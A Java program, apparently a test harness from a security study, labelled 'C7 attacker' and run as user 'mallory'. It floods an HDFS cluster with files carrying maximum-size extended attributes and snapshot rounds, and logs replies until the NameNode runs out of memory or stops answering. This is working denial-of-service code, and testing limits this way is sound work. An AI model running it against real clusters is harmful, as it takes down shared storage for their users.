import java.io.*;
import java.net.ConnectException;
import java.net.SocketTimeoutException;
import java.net.URI;
import java.util.*;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.atomic.*;
import org.apache.hadoop.conf.Configuration;
import org.apache.hadoop.fs.*;
import org.apache.hadoop.hdfs.DistributedFileSystem;
import org.apache.hadoop.ipc.RemoteException;

/**
 * C7 attacker (design §2.5). Run with HADOOP_USER_NAME=mallory.
 * Modes:
 *   fresh  : files [start, files) at root/dNNN/fNNNNNNN (per-dir per directory); each: create+close, then
 *            xattrs x setXAttr(user.xNN, value-len bytes, CREATE)
 *   ring64 : every file is created as in fresh, but its setXAttr calls go to file (i mod 64), flags CREATE|REPLACE
 *   r0a    : R0 (a) checks: 1 file with 32 xattrs + getXAttrs; a 33rd xattr; a 16,385-byte xattr on a second file
 *   as     : files [0, files) under --root (snapshottable), then rounds: createSnapshot(root, r<j>) + REPLACE of every
 *            xattr of every file with a new value; after round --refill-after delete the files, re-create and fill them
 *   delete : delete(--root, recursive)
 * Per call (CSV, --log): thread,file,x,send_ms,reply_ms,cls,msg  (x: 0..n-1 setXAttr, -1 create, -2 close/complete,
 *   -3 getXAttrs, -4 createSnapshot, -5 delete). cls: OK, SIZE (HadoopIllegalArgumentException), IOE (remote
 *   java.io.IOException), OOM (remote OutOfMemoryError), REM:<class>, TMO (timeout), CONN (connection), OTH:<class>.
 * After the first OOM/TMO/CONN reply each thread makes --after-oom more calls, then stops.
 * --hook <script>: run as `<script> <tag>` (and waited for) at phase boundaries (as: after fill, after each round).
 * Summary JSON on stdout at the end.
 */
public class XAttrFill {
  static String uri, root = "/user/mallory/x", mode = "fresh", hook = null, logPath;
  static int perDir = 1000, files = 1, start = 0, nx = 32, nameLen = 3, valueLen = 16381, threads = 16, afterOom = 5;
  static int rounds = 0, refillAfter = 5;
  static FileSystem fs;
  static byte[] value;
  static PrintWriter log;
  static final AtomicLong firstBadMs = new AtomicLong(0);
  static volatile String firstBad = null;
  static final ConcurrentHashMap<String, AtomicLong> counts = new ConcurrentHashMap<>();
  static final AtomicInteger nextFile = new AtomicInteger();
  static final AtomicInteger filesFull = new AtomicInteger();   // files with all xattrs OK
  static final AtomicInteger filesCreated = new AtomicInteger();
  static volatile String check1 = null;
  static final long t00 = System.currentTimeMillis();

  static String path(int i) { return String.format("%s/d%03d/f%07d", root, i / perDir, i); }
  static String xname(int x) { String s = String.format("x%0" + (nameLen - 1) + "d", x); return "user." + s; }

  static synchronized void out(String s) { log.println(s); }

  static String classify(Throwable e) {
    if (e instanceof RemoteException) {
      String c = ((RemoteException) e).getClassName();
      if (c.contains("OutOfMemoryError")) return "OOM";
      if (c.equals("org.apache.hadoop.HadoopIllegalArgumentException")) return "SIZE";
      if (c.equals("java.io.IOException")) return "IOE";
      return "REM:" + c.substring(c.lastIndexOf('.') + 1);
    }
    String m = String.valueOf(e.getMessage());
    if (m.contains("OutOfMemoryError") || m.contains("GC overhead")) return "OOM";
    if (e instanceof SocketTimeoutException || (e.getCause() instanceof SocketTimeoutException)) return "TMO";
    if (e instanceof ConnectException || e instanceof EOFException || e.getCause() instanceof ConnectException
        || e.getCause() instanceof EOFException || m.contains("Connection reset") || m.contains("Connection refused")
        || m.contains("Broken pipe") || e instanceof java.nio.channels.ClosedChannelException) return "CONN";
    if (e instanceof IOException && !(e instanceof RemoteException)) {
      // unwrapped remote exceptions (quota, access, file not found) keep their own class
      String c = e.getClass().getName();
      if (c.startsWith("org.apache.hadoop") || c.startsWith("java.io.FileNotFound")) return "REM:" + e.getClass().getSimpleName();
      return "CONN:" + e.getClass().getSimpleName();
    }
    return "OTH:" + e.getClass().getSimpleName();
  }

  interface Op { void run() throws Exception; }

  /** One logged call. Returns the class string. */
  static String call(int th, int file, int x, Op op) {
    long t0 = System.currentTimeMillis(); String cls, msg = "";
    try { op.run(); cls = "OK"; }
    catch (Throwable e) {
      cls = classify(e);
      msg = String.valueOf(e.getMessage()).replace('\n', ' ').replace(',', ';');
      if (msg.length() > 200) msg = msg.substring(0, 200);
    }
    long t1 = System.currentTimeMillis();
    counts.computeIfAbsent((x >= 0 ? "set:" : x == -1 ? "create:" : x == -2 ? "close:" : "other:") + cls,
        k -> new AtomicLong()).incrementAndGet();
    out(th + "," + (file + 1) + "," + x + "," + t0 + "," + t1 + "," + cls + (msg.isEmpty() ? "" : "," + msg));
    boolean bad = cls.equals("OOM") || cls.equals("TMO") || cls.startsWith("CONN");
    if (bad && firstBadMs.compareAndSet(0, t1)) {
      firstBad = String.format("{\"thread\":%d,\"file\":%d,\"x\":%d,\"cls\":\"%s\",\"reply_ms\":%d,\"msg\":\"%s\"}",
          th, file + 1, x, cls, t1, msg.replace("\"", "'"));
      System.err.println(new Date() + " FIRST BAD " + firstBad);
    }
    return cls;
  }

  static void runHook(String tag) {
    if (hook == null) return;
    try {
      long t0 = System.currentTimeMillis();
      Process p = new ProcessBuilder(hook, tag).inheritIO().start(); p.waitFor();
      out("hook," + tag + ",," + t0 + "," + System.currentTimeMillis() + ",HOOK");
    } catch (Exception e) { System.err.println("hook failed: " + e); }
  }

  /** Thread body for fresh / ring64 / as-fill: returns when files run out or after-oom calls are spent. */
  static void filler(int th, EnumSet<XAttrSetFlag> setFlag, boolean ring, int end, AtomicInteger counter) {
    int after = 0;
    while (true) {
      int i = counter.getAndIncrement();
      if (i >= end) return;
      final String p = path(i);
      final FSDataOutputStream[] o = new FSDataOutputStream[1];
      String c = call(th, i, -1, () -> { o[0] = fs.create(new Path(p), false); });
      if (firstBadMs.get() != 0 && ++after > afterOom) return;
      if (c.equals("OK")) {
        c = call(th, i, -2, () -> o[0].close());
        if (firstBadMs.get() != 0 && ++after > afterOom) return;
        if (!c.equals("OK")) continue;
        filesCreated.incrementAndGet();
      } else continue;
      final String tp = ring ? path(i % 64) : p;
      int ok = 0;
      for (int x = 0; x < nx; x++) {
        final String n = xname(x);
        c = call(th, i, x, () -> fs.setXAttr(new Path(tp), n, value, setFlag));
        if (c.equals("OK")) ok++;
        if (firstBadMs.get() != 0 && ++after > afterOom) return;
      }
      if (ok == nx) filesFull.incrementAndGet();
      if (i == start && check1 == null) check1 = checkXAttrs(th, i, tp);
    }
  }

  static String checkXAttrs(int th, int i, String p) {
    final String[] r = {""};
    call(th, i, -3, () -> {
      Map<String, byte[]> m = fs.getXAttrs(new Path(p));
      TreeMap<Integer, Integer> lens = new TreeMap<>();
      for (byte[] v : m.values()) lens.merge(v.length, 1, Integer::sum);
      r[0] = "{\"path\":\"" + p + "\",\"n\":" + m.size() + ",\"lengths\":\"" + lens + "\"}";
    });
    return r[0];
  }

  static void runThreads(int n, java.util.function.IntConsumer body) throws InterruptedException {
    Thread[] ts = new Thread[n];
    for (int t = 0; t < n; t++) { final int tt = t; ts[t] = new Thread(() -> body.accept(tt), "atk-" + t); ts[t].start(); }
    for (Thread t : ts) t.join();
  }

  public static void main(String[] a) throws Exception {
    for (int i = 0; i < a.length; i++) {
      switch (a[i]) {
        case "--uri": uri = a[++i]; break;
        case "--root": root = a[++i]; break;
        case "--per-dir": perDir = Integer.parseInt(a[++i]); break;
        case "--files": files = Integer.parseInt(a[++i]); break;
        case "--start-file": start = Integer.parseInt(a[++i]); break;
        case "--xattrs": nx = Integer.parseInt(a[++i]); break;
        case "--name-len": nameLen = Integer.parseInt(a[++i]); break;
        case "--value-len": valueLen = Integer.parseInt(a[++i]); break;
        case "--threads": threads = Integer.parseInt(a[++i]); break;
        case "--mode": mode = a[++i]; break;
        case "--after-oom": afterOom = Integer.parseInt(a[++i]); break;
        case "--rounds": rounds = Integer.parseInt(a[++i]); break;
        case "--refill-after": refillAfter = Integer.parseInt(a[++i]); break;
        case "--hook": hook = a[++i]; break;
        case "--log": logPath = a[++i]; break;
        default: throw new IllegalArgumentException(a[i]);
      }
    }
    Configuration conf = new Configuration();
    conf.setInt("ipc.client.rpc-timeout.ms", 600000);
    fs = FileSystem.get(new URI(uri), conf);
    value = new byte[valueLen];
    for (int i = 0; i < valueLen; i++) value[i] = (byte) ('a' + i % 26);
    log = new PrintWriter(new BufferedWriter(new FileWriter(logPath), 1 << 20));
    out("thread,file,x,send_ms,reply_ms,cls,msg");
    // progress reporter
    Thread prog = new Thread(() -> {
      long last = 0;
      while (true) {
        try { Thread.sleep(10000); } catch (InterruptedException e) { return; }
        long tot = counts.entrySet().stream().filter(en -> en.getKey().startsWith("set:")).mapToLong(en -> en.getValue().get()).sum();
        System.err.println(new Date() + " files_created=" + filesCreated.get() + " files_full=" + filesFull.get()
            + " set_calls=" + tot + " rate=" + (tot - last) / 10 + "/s" + (firstBad != null ? " FIRSTBAD" : ""));
        last = tot;
        synchronized (XAttrFill.class) { log.flush(); }
      }
    });
    prog.setDaemon(true); prog.start();
    long T0 = System.currentTimeMillis();
    String extra = "";
    switch (mode) {
      case "fresh":
      case "ring64": {
        nextFile.set(start);
        final boolean ring = mode.equals("ring64");
        EnumSet<XAttrSetFlag> f = ring ? EnumSet.of(XAttrSetFlag.CREATE, XAttrSetFlag.REPLACE) : EnumSet.of(XAttrSetFlag.CREATE);
        runThreads(threads, th -> filler(th, f, ring, files, nextFile));
        if (firstBadMs.get() == 0) extra = ",\"check_end\":" + checkXAttrs(-1, start, ring ? path(start % 64) : path(start));
        break;
      }
      case "r0a": {
        String p1 = path(0), p2 = path(1);
        call(0, 0, -1, () -> fs.create(new Path(p1), false).close());
        for (int x = 0; x < nx; x++) { final String n = xname(x); call(0, 0, x, () -> fs.setXAttr(new Path(p1), n, value, EnumSet.of(XAttrSetFlag.CREATE))); }
        String chk = checkXAttrs(0, 0, p1);
        String c33 = call(0, 0, nx, () -> fs.setXAttr(new Path(p1), xname(nx), value, EnumSet.of(XAttrSetFlag.CREATE)));
        call(0, 1, -1, () -> fs.create(new Path(p2), false).close());
        final byte[] big = new byte[valueLen + 1];
        String cbig = call(0, 1, 0, () -> fs.setXAttr(new Path(p2), xname(0), big, EnumSet.of(XAttrSetFlag.CREATE)));
        extra = ",\"check\":" + chk + ",\"xattr33\":\"" + c33 + "\",\"size16385\":\"" + cbig + "\"";
        break;
      }
      case "as": {
        Path snapRoot = new Path(root);
        nextFile.set(0);
        runThreads(threads, th -> filler(th, EnumSet.of(XAttrSetFlag.CREATE), false, files, nextFile));
        runHook("as-fill");
        int j = 1;
        for (; j <= rounds && firstBadMs.get() == 0; j++) {
          final String sn = "r" + j;
          call(-1, -1, -4, () -> ((DistributedFileSystem) fs).createSnapshot(snapRoot, sn));
          for (int i = 0; i < valueLen; i++) value[i] = (byte) ('a' + (i + j) % 26);
          AtomicInteger c = new AtomicInteger(0);
          runThreads(threads, th -> filler2Replace(th, c));
          runHook("as-r" + j);
          if (j == refillAfter && firstBadMs.get() == 0) {
            call(-1, -1, -5, () -> fs.delete(new Path(root + "/d000"), true));
            runHook("as-deleted");
            nextFile.set(0);
            runThreads(threads, th -> filler(th, EnumSet.of(XAttrSetFlag.CREATE), false, files, nextFile));
            runHook("as-refill");
          }
        }
        extra = ",\"rounds_done\":" + (j - 1);
        break;
      }
      case "delete": {
        call(-1, -1, -5, () -> { if (!fs.delete(new Path(root), true)) throw new IOException("delete returned false"); });
        break;
      }
      default: throw new IllegalArgumentException(mode);
    }
    prog.interrupt();
    long T1 = System.currentTimeMillis();
    synchronized (XAttrFill.class) { log.flush(); log.close(); }
    StringBuilder sb = new StringBuilder("{\"mode\":\"" + mode + "\",\"files_cap\":" + files + ",\"start\":" + start
        + ",\"files_created\":" + filesCreated.get() + ",\"files_full\":" + filesFull.get() + ",\"elapsed_ms\":" + (T1 - T0)
        + ",\"first_bad\":" + firstBad + ",\"check1\":" + (check1 == null || check1.isEmpty() ? "null" : check1) + extra + ",\"counts\":{");
    TreeMap<String, Long> sorted = new TreeMap<>(); counts.forEach((k, v) -> sorted.put(k, v.get()));
    int n = 0; for (Map.Entry<String, Long> e : sorted.entrySet()) sb.append(n++ > 0 ? "," : "").append("\"").append(e.getKey()).append("\":").append(e.getValue());
    sb.append("}}");
    System.out.println(sb);
    System.exit(0);
  }

  /** AS round body: REPLACE every xattr of every file [0, files) with the current value. */
  static void filler2Replace(int th, AtomicInteger counter) {
    int after = 0;
    while (true) {
      int i = counter.getAndIncrement();
      if (i >= files) return;
      final String p = path(i);
      for (int x = 0; x < nx; x++) {
        final String n = xname(x);
        call(th, i, x, () -> fs.setXAttr(new Path(p), n, value, EnumSet.of(XAttrSetFlag.REPLACE)));
        if (firstBadMs.get() != 0 && ++after > afterOom) return;
      }
    }
  }
}
